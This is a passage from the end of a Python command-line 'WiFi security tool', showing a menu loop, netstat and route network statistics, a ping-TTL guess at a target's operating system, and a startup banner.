                    if not self.target_ip:
                        ip = input("[*] Enter target IP: ")
                        if ip:
                            self.target_ip = ip
                    if self.target_ip:
                        self.os_detection(self.target_ip)
                
                elif choice == '5':
                    break
                
                input(f"\n{self.colors['yellow']}[*] Press Enter...{self.colors['reset']}")
                
            except Exception as e:
                self.print_colored(f"[!] Error: {e}", 'red')
                time.sleep(2)
    
    def show_network_stats(self):
        """Show network statistics"""
        print("\n" + "="*60)
        print("NETWORK STATISTICS")
        print("="*60)
        
        if self.os_type == 'windows':
            print("\n[+] Interface Statistics:")
            subprocess.run(['netstat', '-e'])
            print("\n[+] Active Connections:")
            subprocess.run(['netstat', '-an', '|', 'findstr', 'ESTABLISHED'], shell=True)
        else:
            print("\n[+] Interface Statistics:")
            subprocess.run(['netstat', '-i'])
            print("\n[+] Routing Table:")
            subprocess.run(['route', '-n'])
    
    def os_detection(self, target_ip):
        """Attempt OS detection"""
        print(f"\n[*] Detecting OS for {target_ip}")
        
        try:
            if self.os_type == 'windows':
                result = subprocess.run(['ping', '-n', '1', target_ip], 
                                      capture_output=True, text=True)
            else:
                result = subprocess.run(['ping', '-c', '1', target_ip], 
                                      capture_output=True, text=True)
            
            ttl_match = re.search(r'ttl=(\d+)', result.stdout, re.IGNORECASE)
            if ttl_match:
                ttl = int(ttl_match.group(1))
                if ttl <= 64:
                    os_type = "Linux/Unix/Android"
                elif ttl <= 128:
                    os_type = "Windows"
                elif ttl <= 255:
                    os_type = "Cisco/Network Device"
                else:
                    os_type = "Unknown"
                print(f"[+] OS: {os_type} (TTL: {ttl})")
            else:
                print("[!] Could not determine OS")
        except Exception as e:
            print(f"[!] Error: {e}")

def main():
    tool = CrossPlatformWiFiTool()
    
    # Display startup
    tool.clear_screen()
    print(f"""
    {tool.colors['bold']}{tool.colors['cyan']}
    ╔═══════════════════════════════════════════════════════════════════╗
    ║     Cross-Platform WiFi Security Tool v8.0                        ║
    ║     Running on: {tool.os_type.upper():<20}                           ║
    ║     Platform Optimized Mode                                        ║
    ║     Initializing...                                               ║
    ╚═══════════════════════════════════════════════════════════════════╝
    {tool.colors['reset']}
    """)
    
    time.sleep(2)
    
    # Run main menu
    tool.main_menu()

if __name__ == "__main__":
    main()